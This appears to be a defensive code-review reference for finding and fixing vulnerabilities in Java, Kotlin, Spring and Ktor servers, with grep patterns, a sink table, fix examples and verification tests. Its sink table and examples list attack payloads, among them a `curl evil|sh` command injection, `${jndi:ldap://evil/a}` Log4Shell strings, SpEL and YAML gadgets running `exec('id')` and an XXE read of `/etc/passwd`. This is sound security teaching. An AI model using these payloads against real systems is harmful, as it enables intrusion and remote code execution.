# Java / Kotlin (Spring Boot, Spring Security, Jakarta EE, JPA/Hibernate)

Load when the repo has `pom.xml`, `build.gradle(.kts)`, `*.java`, `*.kt`, or Spring/Jakarta configuration, and the code runs on a server. Java or Kotlin only under an Android app: load mobile-apps.md instead. Scala: use the tables here, then the Scala section of lang-shell-sql-other.md.

## Grep first

```bash
# Deserialization, expression languages, JNDI, reflection
rg -n -t java -t kotlin -e 'ObjectInputStream|readObject\(|readUnshared\(' -e 'XMLDecoder' -e 'XStream' \
  -e 'enableDefaultTyping|activateDefaultTyping|JsonTypeInfo\.Id\.(CLASS|MINIMAL_CLASS)' \
  -e 'new Yaml\(' -e 'Kryo|Hessian|SerializationUtils\.deserialize|fromXML\(' \
  -e 'parseExpression\(|StandardEvaluationContext|SpelExpressionParser' -e 'Ognl|MVEL|ScriptEngine|GroovyShell|eval\(' \
  -e 'InitialContext|\.lookup\(|JndiTemplate' -e 'Class\.forName\(|\.newInstance\(|getMethod\(' \
  -e 'log4j-core|\$\{jndi:' .

# Injection: SQL/JPQL, command, XXE, paths, SSRF
rg -n -t java -t kotlin -e 'createStatement|executeQuery\(\s*"[^"]*"\s*\+|execute(Update)?\(\s*".*\+' \
  -e 'createQuery\(\s*".*\+|createNativeQuery\(\s*".*\+|String\.format\("(?i)(SELECT|UPDATE|DELETE|INSERT)' \
  -e '"(?i)(select|update|delete|insert)\b[^"]*\$\{?\w' -e 'JpaSort\.unsafe|Sort\.by\([^)]*(param|request|sort)' \
  -e 'jdbcTemplate\.\w+\(\s*".*\+' -e '@Query\([^)]*\+' -e 'Runtime\.getRuntime\(\)\.exec|ProcessBuilder\(' \
  -e 'DocumentBuilderFactory|SAXParserFactory|XMLInputFactory|TransformerFactory|SchemaFactory|SAXReader|SAXBuilder|Unmarshaller' \
  -e 'new File\([^)]*,|Paths\.get\(|Path\.of\(|getResourceAsStream\(' \
  -e 'RestTemplate|WebClient|new URL\(|URI\.create\(|HttpClient\.newHttpClient|openConnection\(' -e '"redirect:"\s*\+|sendRedirect\(' \
  -e 'getNextEntry\(|ZipFile\(' -e 'new Random\(|Math\.random\(' -e 'parseUnsecuredClaims|parseClaimsJwt|\.parse\(\s*\w*[Tt]oken\)|setSigningKey' .
rg -n -g '*.xml' -e '\$\{' .   # MyBatis `${}` is string substitution (SQLi); `#{}` binds

# Spring config opt-outs
rg -n -e 'csrf\(\s*\w*\s*->\s*\w+\.disable|csrf\(AbstractHttpConfigurer::disable|csrf \{ disable' \
  -e 'permitAll\(\)|anyRequest\(\)\.permitAll|web\.ignoring' -e '@CrossOrigin|(?i:allowedOrigins)\(\s*(List\.of\()?"\*"|(?i:allowedOriginPatterns)' \
  -e 'management\.endpoints\.web\.exposure\.include|management\.endpoint\.\w+\.enabled|heapdump|jolokia' \
  -e 'NoOpPasswordEncoder|MessageDigest\.getInstance\("(MD5|SHA-?1)' -e 'TrustAllCerts|X509TrustManager|NoopHostnameVerifier' \
  -e 'th:utext|\[\(\$\{|__\$\{|<%=|escapeXml="false"' -e '@RequestBody\s+\w+Entity|@ModelAttribute' \
  -e 'include-stacktrace=always|include-message=always|h2\.console\.enabled=true|spring\.devtools' \
  -g '*.java' -g '*.kt' -g '*.properties' -g '*.yml' -g '*.yaml' -g '*.xml' -g '*.html' -g '*.jsp' .
rg -n -g 'pom.xml' -g '*.gradle*' -g '*.toml' -e 'log4j-core|commons-collections|xstream|jackson-databind|snakeyaml|jjwt|spring-boot-starter-parent' -A2 .   # versions to check against advisories
rg -n -g '*.properties' -g '*.y*ml' -e 'include:\s*["\x27]?\*|exposure\.include=\*|show-details:\s*always|heapdump|endpoints\.web' .   # Actuator exposure
rg -n -t java -t kotlin -e 'Pattern\.compile\(.*\([^)]*[+*]\)[+*{]' -e '\.parse\(\s*\w+\s*\)\s*\.getBody|parser\(\)\s*\.setSigningKey' -e 'AES/ECB|"AES"\)|DES/' .   # ReDoS, jjwt parse() (accepts unsigned), ECB
rg -n -t kotlin -e 'install\((Authentication|Sessions|CORS|StatusPages|RateLimit|CSRF)\)|authenticate\(|anyHost\(\)|allowCredentials\s*=\s*true' -e 'JWT\.decode\(|Algorithm\.none|acceptLeeway|cookie\.(secure|httpOnly)\s*=\s*false|cookie<|SessionTransportTransformer' -e 'stackTraceToString\(\)|respond\w*\([^)]*cause\.(message|localizedMessage)|developmentMode' -e '\bexec\(\s*"[^"]*\$|client\.(get|post|request)\(\s*[a-z]\w*\s*[,)]|respondFile\(|respondRedirect\(\s*call\.|call\.receive<\w*(Entity|Row|Record|Table)\b' .   # Ktor (§Ktor): plugin inventory (a missing one is a finding), auth blocks, CORS, JWT/session config, error leaks, raw SQL, SSRF, file/redirect sinks
rg -n -g 'AndroidManifest.xml' -e 'exported="true"|usesCleartextTraffic="true"|allowBackup="true"|debuggable="true"|android:scheme=|BROWSABLE|meta-data.*(key|token|secret)' .   # Android manifest (§Android)
rg -n -t kotlin -t java -e 'addJavascriptInterface|javaScriptEnabled\s*=\s*true|setJavaScriptEnabled\(true\)|loadUrl\(|setAllowFileAccess|onReceivedSslError|X509TrustManager|HostnameVerifier' -e 'getSharedPreferences|MODE_WORLD|\.host\??\.(contains|startsWith|endsWith)\(|intent\.(data|getStringExtra)|"http://' .   # WebView bridges, weak host checks, token storage, cleartext
rg -n -t java -t kotlin -e 'ThreadLocal|\bstatic\s+(volatile\s+)?\w[\w<>, ]*\s+\w*([uU]ser|[tT]enant|[pP]rincipal|[sS]ession|[rR]equest)\w*\s*(=|;)' -e 'private\s+(User|Tenant|Principal|HttpServletRequest|HttpSession|Authentication)\w*\s+\w+\s*(=\s*null)?;' -e '^\s*(private )?(var|lateinit var)\s+(?i:\w*(user|tenant|principal|session|request))\w*' -e '\bnative\s+[\w\[\]]+\s+\w+\(|external fun |System\.load(Library)?\(|MemorySegment\.' -e 'EndpointRequest\.|PathRequest\.|filterExpression\(' .   # state shared between requests, JNI, Boot matchers, vector-store filters
```

## Sink table

| Sink / pattern | Vulnerability (CWE) | How an attacker exploits it | Safe replacement |
|---|---|---|---|
| `ObjectInputStream.readObject` on network/cookie/cache data | Deserialization RCE (CWE-502) | ysoserial gadget chain (CommonsCollections, Spring, etc.) | JSON DTOs; else `ObjectInputFilter` allowlist (JEP 290/415), `jdk.serialFilter` |
| `XMLDecoder`, XStream <1.4.18 without allowlist | Deserialization RCE (CWE-502) | `<object class="java.lang.ProcessBuilder">` | Don't use XMLDecoder; XStream `addPermission(NoTypePermission.NONE)` + `allowTypes` |
| Jackson `activateDefaultTyping`, `@JsonTypeInfo(use=Id.CLASS)` | Polymorphic deserialization (CWE-502) | `["com.zaxxer.hikari.HikariConfig",{"metricRegistry":"ldap://evil/x"}]` | No default typing; `Id.NAME` with `@JsonSubTypes`; `BasicPolymorphicTypeValidator` allowlist |
| SnakeYAML `new Yaml().load` (<2.0) | Deserialization (CWE-502) | `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader ...]` | SnakeYAML 2.x (global tags blocked by default) or `new Yaml(new SafeConstructor(new LoaderOptions()))` |
| `InitialContext.lookup(user)`, Log4j 2 <2.17.1 message lookups | JNDI injection / Log4Shell CVE-2021-44228 (CWE-917/502) | `${jndi:ldap://evil/a}` in a logged header loads remote class | Never lookup user-controlled names; Log4j >= 2.17.1 (2.12.4/2.3.2 for old Java); JDK `trustURLCodebase=false` |
| SpEL `parseExpression(user)` with `StandardEvaluationContext` | Expression injection (CWE-917) | `T(java.lang.Runtime).getRuntime().exec('id')` | Don't evaluate user expressions; `SimpleEvaluationContext.forReadOnlyDataBinding()` |
| OGNL/MVEL/`ScriptEngine.eval`/`GroovyShell` | Code injection (CWE-94/917) | Struts-style `%{(#rt=@java.lang.Runtime@getRuntime()).exec('id')}` | Remove; sandboxed DSL with allowlist |
| `Statement` + concat, `createQuery("..."+x)`, Kotlin `"... WHERE id = $id"`, `jdbcTemplate.query("..."+x)`, MyBatis `${}` | SQL/HQL/JPQL injection (CWE-89/564) | `' OR '1'='1`, HQL `UNION`-less blind extraction | `PreparedStatement`, `:name` params, Criteria API, `NamedParameterJdbcTemplate`, MyBatis `#{}`; allowlist ORDER BY columns |
| Spring Data custom repo impls building JPQL strings; `JpaSort.unsafe(userSort)` | SQL/JPQL injection (CWE-89) | Derived queries and `@Query` with `:param`/`?1` are bound; `JpaSort.unsafe` and concatenated strings in `*RepositoryImpl` are not | Bind parameters; `Sort.by(allowlistedProperty)` (plain `Sort` is validated against entity properties) |
| `Runtime.exec(String)`, `ProcessBuilder("sh","-c",cmd)` | Command injection (CWE-78) | `; curl evil\|sh` (via `sh -c`); `Runtime.exec(String)` tokenizes, so injection is argument injection (CWE-88) | `new ProcessBuilder(List.of("convert","--",file))`, validate |
| `DocumentBuilderFactory.newInstance()` etc. without features | XXE (CWE-611) | `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` | `disallow-doctype-decl=true` + `FEATURE_SECURE_PROCESSING`; StAX `SUPPORT_DTD=false` |
| `new File(base, user)`, `Paths.get(base, user)`, `getResource(user)` | Path traversal (CWE-22) | `../../WEB-INF/web.xml` | `base = base.toAbsolutePath().normalize(); p = base.resolve(x).normalize(); p.startsWith(base)` (`Path.startsWith` compares components; `String.startsWith` does not); `toRealPath()` if symlinks possible |
| `RestTemplate.getForObject(userUrl)`, `new URL(u).openStream()` | SSRF (CWE-918) | IMDS, internal admin, `jar:`/`file:` URLs | Host/scheme allowlist, resolve-and-block private IPs, no redirects |
| Actuator `exposure.include=*` | Info leak / RCE (CWE-200/215) | `/actuator/heapdump` yields secrets/sessions; `/env` + `/refresh` or `jolokia` chains to RCE | Expose `health,info` only; separate management port; require ADMIN role |
| `csrf.disable()` on cookie-session app | CSRF (CWE-352) | Cross-site POST changes email/password | Keep CSRF; `ignoringRequestMatchers` only for stateless token APIs |
| `permitAll()` on broad matcher, missing `@PreAuthorize` | Missing authz (CWE-862/863/639) | Hit `/api/admin/**` or other users' IDs | Deny by default `anyRequest().authenticated()`; `@PreAuthorize("@authz.owns(#id)")`; `@EnableMethodSecurity` |
| `@RequestBody UserEntity`, `@ModelAttribute` to entity | Mass assignment (CWE-915) | `{"role":"ADMIN"}`; Spring4Shell (CVE-2022-22965) abused data binding to `class.module.classLoader` | DTO records; `@InitBinder setAllowedFields` |
| Thymeleaf `th:utext`, JSP `<%= %>`, `escapeXml="false"` | XSS (CWE-79) | Stored script | `th:text`, `<c:out>`, OWASP Java Encoder |
| Thymeleaf view name from input (`return "user/" + lang`) | SSTI / expression injection (CWE-1336) | `__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x` | Allowlist view names; `@ResponseBody`; avoid preprocessing `__${}__` |
| Custom `X509TrustManager` accepting all, `NoopHostnameVerifier` | Cert validation (CWE-295) | MITM | Default trust store; pin if needed |
| `"redirect:" + param`, `response.sendRedirect(param)` | Open redirect (CWE-601) | `next=//evil.com` | Allowlist named targets or same-origin relative paths |
| `ZipInputStream` entry name joined to dest | Zip-slip (CWE-22) | Entry `../../opt/app/lib/x.jar` | `dest.resolve(name).normalize()`, check `startsWith(dest)` before writing; cap sizes |
| `java.util.Random`/`Math.random` for tokens | Weak PRNG (CWE-338) | LCG state recovered from two outputs | `SecureRandom` |
| jjwt `parseUnsecuredClaims`/old `parseClaimsJwt`, Nimbus without `JWSVerifier`/algorithm pin | JWT bypass (CWE-347) | Unsigned or `alg:none` token accepted | jjwt 0.12 `Jwts.parser().verifyWith(key).requireIssuer(..).build().parseSignedClaims(t)`; Spring `NimbusJwtDecoder.withPublicKey(..).signatureAlgorithm(RS256)` + audience validator |
| User data in a field of a singleton (`@Service`, `@Component`, `@Controller`, servlet), a `static`, or a `ThreadLocal` that is never cleared | Shared state between requests (CWE-362/488) | Only load is needed: request B overwrites the field, or a pooled thread still holds the last user, and A gets B's data | Method arguments, `@RequestScope` bean, `SecurityContextHolder`; `ThreadLocal.remove()` in `finally`. Test: two users in parallel, assert no crossover |
| Formula, rule or workflow text from users (SpEL, MVEL, Groovy, JEXL, `ScriptEngine`) behind a list of forbidden words or a "sandbox" | Sandbox escape (CWE-94/693) | A feature the filter forgot reaches a class or its loader, then runs code. Hidden variant: a filter **key** from the user in a search library that builds SpEL (Spring AI `SimpleVectorStore`, CVE-2026-22738, fixed in 1.0.5 and 1.1.4) | A small language with a fixed list of functions (CEL), or a separate process without secrets and network; keys from a fixed list. Treat "may edit a workflow" as "may run code" |
| `native` methods, `external fun`, `System.load` | Memory corruption in native code (CWE-787/125) | A length or buffer from input is trusted by the C side | `lang-rust-c-cpp.md`, "Native code called from safe languages" |
| `server.error.include-stacktrace=always`, H2 console / devtools in prod | Info leak / RCE (CWE-209/489) | Stack traces; H2 console JNDI/`CREATE ALIAS` code exec | Defaults (`never`); disable H2 console and devtools outside dev |

## Key classes: vulnerable vs fixed

**Native deserialization**: a base64 cookie containing a ysoserial chain runs `id` on the server.
```java
// Vulnerable
Object o = new ObjectInputStream(req.getInputStream()).readObject();
// Fixed (prefer JSON DTOs; if Java serialization is mandatory)
ObjectInputStream ois = new ObjectInputStream(in);
ois.setObjectInputFilter(ObjectInputFilter.Config.createFilter(   // explicit classes, reject everything else
    "com.example.dto.CartDto;com.example.dto.Item;java.util.ArrayList;java.lang.String;!*;maxdepth=10;maxrefs=1000;maxbytes=65536"));
CartDto c = (CartDto) ois.readObject();
```

**XXE**: uploaded XML reads local files or makes SSRF requests.
```java
// Vulnerable
DocumentBuilder db = DocumentBuilderFactory.newInstance().newDocumentBuilder();
// Fixed
DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();
f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
f.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
f.setXIncludeAware(false); f.setExpandEntityReferences(false);
// StAX: xif.setProperty(XMLInputFactory.SUPPORT_DTD, false);
//       xif.setProperty(XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false);
// Transformer/Schema: setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, ""); ACCESS_EXTERNAL_STYLESHEET/SCHEMA ""
```

**SpEL injection**: `?filter=T(java.lang.Runtime).getRuntime().exec('id')` executes.
```java
// Vulnerable
new SpelExpressionParser().parseExpression(filter).getValue(new StandardEvaluationContext(obj));
// Fixed
EvaluationContext ctx = SimpleEvaluationContext.forReadOnlyDataBinding().build();
// better: map allowed filter names to predicates; never parse user strings
```

**JNDI / Log4Shell-style lookups**: `User-Agent: ${jndi:ldap://evil/a}` gets logged and loads attacker class.
```java
// Vulnerable
ctx.lookup(req.getParameter("ds"));                // JNDI injection
log.info("UA: " + ua);                              // with log4j-core < 2.17.1
// Fixed
DataSource ds = ALLOWED_DS.get(req.getParameter("ds")); // fixed map
log.info("UA: {}", ua);                             // parameterized + log4j-core >= 2.17.1
```

**JPA/JDBC injection**: `name=' OR '1'='1` returns all users.
```java
// Vulnerable
em.createQuery("SELECT u FROM User u WHERE u.name = '" + name + "'");
jdbc.queryForList("SELECT * FROM t ORDER BY " + sort);
// Fixed
em.createQuery("SELECT u FROM User u WHERE u.name = :n", User.class).setParameter("n", name);
String col = Map.of("name","name","date","created_at").getOrDefault(sort, "id");
```

**Command injection**: `file=x.png;id` via `sh -c`.
```java
// Vulnerable
new ProcessBuilder("sh", "-c", "convert " + file + " out.png").start();
// Fixed
Path src = uploadDir.resolve(upload.id() + ".png");   // server-generated name, never the client filename
new ProcessBuilder(List.of("convert", src.toString(), "out.png")).start();  // argv, no shell
```

**Spring Security CSRF + authz**: cookie-session app with CSRF off and broad `permitAll`.
```java
// Vulnerable
http.csrf(AbstractHttpConfigurer::disable)
    .authorizeHttpRequests(a -> a.requestMatchers("/api/**").permitAll());
// Fixed
http.csrf(Customizer.withDefaults())
    .authorizeHttpRequests(a -> a
        .requestMatchers("/public/**").permitAll()
        .requestMatchers("/admin/**").hasRole("ADMIN")
        .anyRequest().authenticated());
// + @EnableMethodSecurity and @PreAuthorize("@orderAuthz.canRead(#id, authentication)")
```

**Actuator exposure**: `GET /actuator/heapdump` leaks DB passwords and session tokens.
```properties
# Vulnerable
management.endpoints.web.exposure.include=*
# Fixed
management.endpoints.web.exposure.include=health,info
management.server.port=9090          # internal only
management.endpoint.health.show-details=when-authorized
```

**Jackson polymorphic typing**: gadget class in `@class` triggers JNDI/RCE.
```java
// Vulnerable
mapper.activateDefaultTyping(LaissezFaireSubTypeValidator.instance, DefaultTyping.EVERYTHING);
// Fixed
@JsonTypeInfo(use = JsonTypeInfo.Id.NAME) @JsonSubTypes({@Type(value=Card.class, name="card")})
interface Payment {}
```

## Framework secure defaults and how they get disabled

| Area | Default | Disabled by |
|---|---|---|
| Spring Security CSRF | On for unsafe methods | `csrf.disable()`, `csrf(AbstractHttpConfigurer::disable)`, Kotlin `csrf { disable() }`, XML `<csrf disabled="true"/>`, overly broad `ignoringRequestMatchers` |
| Spring Security authz | Boot with no custom chain: everything authenticated. A custom `SecurityFilterChain` secures only what its rules say; end it with `anyRequest().authenticated()` or `denyAll()` | `permitAll()` wildcards, `web.ignoring()` (skips the whole filter chain), matcher order mistakes, `@PreAuthorize` without `@EnableMethodSecurity` |
| Spring Security headers | HSTS, X-Content-Type-Options, X-Frame-Options DENY, cache-control | `headers(h -> h.disable())`, `frameOptions().disable()` |
| Password storage | `DelegatingPasswordEncoder` (bcrypt) | `NoOpPasswordEncoder`, `{noop}` prefix, MD5/SHA-1 |
| Actuator | Web exposure `health` only (Boot 2.x+) | `exposure.include=*`, `jolokia`, `heapdump`, `env` exposed without auth |
| CORS | Off | `@CrossOrigin` with no args (= all origins), `allowedOriginPatterns("*")` + `allowCredentials(true)` |
| Thymeleaf | `th:text` escapes | `th:utext`, view names from input |
| JDK serialization | No filter | Must set `jdk.serialFilter` or per-stream `ObjectInputFilter` |
| JAXP | XXE-capable defaults in many factories | Must set features per factory (see above) |
| Kotlin | Null-safety; same JVM sinks | `!!`, Java interop, `Runtime.exec` the same |
| Spring MVC request mapping | `@RequestMapping` without `method` matches every HTTP verb; HEAD is answered by the GET handler | A security rule that names one method (`requestMatchers(HttpMethod.GET, ...)`) while the handler accepts all; `HiddenHttpMethodFilter` enabled (`spring.mvc.hiddenmethod.filter.enabled=true`; off by default in recent Boot, verify) so `_method` turns a POST into DELETE |
| Spring path handling | `StrictHttpFirewall` rejects `;`, encoded slashes, `//` and similar | `setAllowSemicolon(true)`, `setAllowUrlEncodedSlash(true)`, a `DefaultHttpFirewall` bean; security rules as path strings that differ from what MVC matches (trailing slash, suffix); Boot's own `EndpointRequest` and `PathRequest` matchers missed paths with a trailing slash (CVE-2026-59414, fixed in 4.0.10 and 4.1.3; the GitHub advisory lists no fixed version for 2.7 and 3.x, so request `/actuator/env/` without a login to check); a gateway in front that decides on the raw path (`/public/..;/admin`) while Tomcat drops the `;` part |
| Jackson request binding | Spring Boot disables `FAIL_ON_UNKNOWN_PROPERTIES`, so extra JSON fields are ignored silently; XML bodies are accepted once `jackson-dataformat-xml` is on the classpath | `@RequestBody` bound to a JPA entity (mass assignment); no `consumes = "application/json"`; default typing / `@JsonTypeInfo(use = Id.CLASS)` (deserialization) |
| Spring Data REST | Every repository becomes a CRUD API | `spring-boot-starter-data-rest` present without `@RepositoryRestResource(exported = false)` or a restrictive detection strategy; no method security on repository methods |
| Spring for GraphQL / graphql-java / DGS | Introspection on; no depth or complexity limit | No `MaxQueryDepthInstrumentation` / `MaxQueryComplexityInstrumentation`; introspection and GraphiQL left on in production (`spring.graphql.schema.introspection.enabled`, `spring.graphql.graphiql.enabled`; verify property names); nested field resolvers without checks |
| grpc-java | No auth; plaintext when asked | `usePlaintext()` off loopback; server built without a `ServerInterceptor` that denies unlisted methods; `ProtoReflectionService` added in production; identity read from `Metadata` headers; `maxInboundMessageSize` raised without need |

## Tools

```bash
semgrep --config p/java --config p/kotlin --config p/spring --config p/findsecbugs .
mvn com.github.spotbugs:spotbugs-maven-plugin:check   # with findsecbugs-plugin: OBJECT_DESERIALIZATION, XXE_DOCUMENT, SQL_INJECTION_JPA, SPEL_INJECTION, SPRING_CSRF_PROTECTION_DISABLED, COMMAND_INJECTION
codeql database create db --language=java-kotlin --command='mvn -B -DskipTests package' && \
  codeql database analyze db codeql/java-queries:codeql-suites/java-security-extended.qls --format=sarif-latest -o java.sarif
mvn org.owasp:dependency-check-maven:check            # or gradle dependencyCheckAnalyze
osv-scanner -r .                                      # reads pom.xml / gradle lockfiles
mvn dependency:tree | rg 'log4j-core|commons-collections|snakeyaml|xstream|jackson-databind'
```

## Fix verification

- Deserialization: integration test posts a serialized `java.util.HashMap` with a disallowed class (or ysoserial URLDNS payload) and asserts `InvalidClassException` / 400 and no DNS callback.
- XXE: parse a doc with external entity pointing at a temp file containing a canary; assert exception (`DOCTYPE is disallowed`) and canary absent from output.
- SpEL/OGNL: input `T(java.lang.System).getProperty('user.home')` returns 400 or literal, never the property value.
- JNDI: log `${jndi:ldap://127.0.0.1:1389/x}` with a local listener; assert no connection. Check `log4j-core` version in an SCA gate.
- SQLi: `@DataJpaTest` with `' OR '1'='1` returns empty; `ORDER BY` with `name;DROP TABLE` falls back to default.
- CSRF/authz: `MockMvc` POST without `csrf()` gives 403; user A GET `/orders/{B's id}` gives 403/404; anonymous `/admin/**` gives 401.
- Actuator: `GET /actuator/heapdump` and `/actuator/env` return 404 on the public port.
- JWT: tokens with `alg:none`, wrong key, wrong `aud`/`iss`, expired each give 401 (`MockMvc` with `jwt()` post-processor for the happy path only).
- Zip-slip/redirect: archive with `../evil` entry is rejected; `next=//evil.com` redirects to `/`.

## Ktor
Ktor installs nothing by default: no auth, CSRF, CORS, security headers, rate limit or error pages. Every protection is a plugin someone must `install` and apply to routes, so first list what is installed, then look for routes it does not cover.

| Area | What goes wrong | Fix |
|---|---|---|
| Routing | Routes declared outside an `authenticate("name") { }` block are public; a new route file added to `routing { }` but not nested under the block; `authenticate(optional = true)` (or `strategy = Optional`) with handlers that never check `call.principal()` is null; role checks missing (Ktor has authentication only, authorization is your code) | Put all routes under `authenticate`, list public ones explicitly; object-level checks in handlers (access-control-and-apis.md) |
| JWT (`ktor-server-auth-jwt`, auth0 java-jwt) | `verifier(JWT.require(algorithm).build())` without `.withIssuer()`/`.withAudience()`; HMAC secret hardcoded or short; `Algorithm.none()`; algorithm chosen from the token header; large `acceptLeeway`; `validate { JWTPrincipal(it.payload) }` with no claim checks (signature is still verified, but subject/tenant/revocation are not); `JWT.decode(token)` used for decisions (decode does not verify) | Pin one algorithm; issuer + audience in the verifier; small leeway (seconds); `validate` returns null unless required claims and user state check out; JWKS via `JwkProviderBuilder` with caching and rate limit for RS/ES keys |
| Sessions/cookies | `cookie<S>("name")` with no storage argument keeps the session data in the cookie; without `transform(SessionTransportTransformerMessageAuthentication(key))` (or `...Encrypt`) the client can edit it (CWE-565); `cookie.secure = false` (check the default for your version; verify against current docs), missing `cookie.extensions["SameSite"]`; signing key in source; `SessionStorageMemory` in production (no expiry control, lost on restart); session not cleared (`call.sessions.clear`) on logout | Server-side storage with an opaque ID, or signed+encrypted cookie; `secure = true`, `httpOnly = true`, SameSite `lax`/`strict`, `maxAge`; key from secret store |
| CORS plugin | `anyHost()`, especially with `allowCredentials = true`; `allowHost("example.com")` without `schemes = listOf("https")`; `allowOrigins { true }` predicates; reflecting subdomains broadly | Explicit `allowHost` list with https; credentials only for those origins |
| ContentNegotiation | kotlinx.serialization polymorphism is closed (sealed classes or subclasses registered in a `SerializersModule`), so it is not a gadget sink by itself; review open `polymorphic(Any::class)` registrations for subclasses with side effects. Real risks: `call.receive<UserEntity>()` straight into a DB entity (mass assignment, CWE-915), `ignoreUnknownKeys = true` hiding injected fields, responding with entities that carry `passwordHash`. With the Jackson converter the default-typing rules in the sink table apply | Request/response DTOs; map allowed fields by hand |
| StatusPages | `exception<Throwable> { call, cause -> call.respondText(cause.stackTraceToString()) }` or `cause.message`/`localizedMessage` in the body leaks SQL, paths, class names (CWE-209); `developmentMode`/`io.ktor.development=true` in production | Generic body + correlation ID; log the cause server-side; development mode off |
| HttpClient | `client.get(userUrl)` is SSRF (CWE-918); redirects are followed by default (`followRedirects`; verify against current docs); engine TLS overrides (CIO `https { trustManager = ... }`, OkHttp/Apache custom trust) | Scheme + host allowlist, resolve and block private/link-local IPs, `followRedirects = false` or re-validate each hop, timeouts (`HttpTimeout`) |
| Exposed / JDBC | `exec("SELECT ... $id")`, `TransactionManager.current().exec(...)` and `connection.prepareStatement("...$x")` with Kotlin string templates are concatenation (CWE-89); custom `Op`/`CustomFunction`/`orderBy` built from request strings | Exposed DSL/DAO (parameterized); `exec(sql, args = listOf(type to value))`; allowlist sort columns |
| CSRF | Cookie-session apps have no CSRF protection unless added; bearer-header APIs do not need it | SameSite cookies plus Origin/`Sec-Fetch-Site` check or token; recent Ktor ships a `CSRF` plugin (`ktor-server-csrf`; verify against current docs) |
| Rate limiting | No `install(RateLimit)`; installed but routes not wrapped in `rateLimit(RateLimitName("login")) { }`; default key is global rather than per client; `requestKey` from `X-Forwarded-For` while `XForwardedHeaders`/`ForwardedHeaders` trusts any sender | Per-IP and per-account limits on login, reset, OTP, expensive routes; forwarded headers only behind a trusted proxy |
| Files, redirects, HTML | `call.respondFile(File(base, call.parameters["name"]!!))` (CWE-22), `call.respondRedirect(call.parameters["next"]!!)` (CWE-601), `respondText(..., ContentType.Text.Html)` with interpolated input or kotlinx.html `unsafe { raw(x) }` (CWE-79), `receiveMultipart()` with no size cap | Normalize + `startsWith(base)` check; relative-path allowlist for redirects; kotlinx.html default escaping; multipart `formFieldLimit` and per-file size checks |

```kotlin
// Vulnerable: public route beside the auth block, verifier without iss/aud, client-editable session cookie, open CORS
routing { authenticate("jwt") { get("/me") { /*...*/ } }; delete("/users/{id}") { /*...*/ } }
jwt("jwt") { verifier(JWT.require(Algorithm.HMAC256("secret")).build()); validate { JWTPrincipal(it.payload) } }
install(Sessions) { cookie<UserSession>("s") }
install(CORS) { anyHost(); allowCredentials = true }
// Fixed
routing { get("/health") { /*...*/ }; authenticate("jwt") { get("/me") { /*...*/ }; delete("/users/{id}") { /* + owner/role check */ } } }
jwt("jwt") {
    verifier(JWT.require(Algorithm.RSA256(publicKey, null)).withIssuer(issuer).withAudience(audience).acceptLeeway(5).build())
    validate { c -> c.payload.subject?.takeIf { users.isActive(it) }?.let { JWTPrincipal(c.payload) } }
}
install(Sessions) { cookie<UserSession>("s", storage) { cookie.secure = true; cookie.httpOnly = true; cookie.extensions["SameSite"] = "lax" } }
install(CORS) { allowHost("app.example.com", schemes = listOf("https")); allowCredentials = true }
```

Tests: `testApplication { }`: each protected route returns 401 without a token and 403/404 for another user's object; tokens with wrong `iss`/`aud`, expired, or `alg` changed return 401; a tampered session cookie is rejected; `Origin: https://evil.tld` gets no `Access-Control-Allow-Origin`; a forced exception returns a body without the message or stack trace.

## Android
Android apps are covered in `references/mobile-apps.md` (with iOS, React Native and Flutter): secrets in the APK, storage, network config, deep links/intents, WebViews, auth, manifest and FileProvider config.
Load it whenever `AndroidManifest.xml` is present. The two Android `rg` lines in the Grep-first block above are a quick first pass; `mobile-apps.md` has the full set.
JVM sinks in Android code (SQL, deserialization, XXE, crypto, path traversal) still use the tables in this file.
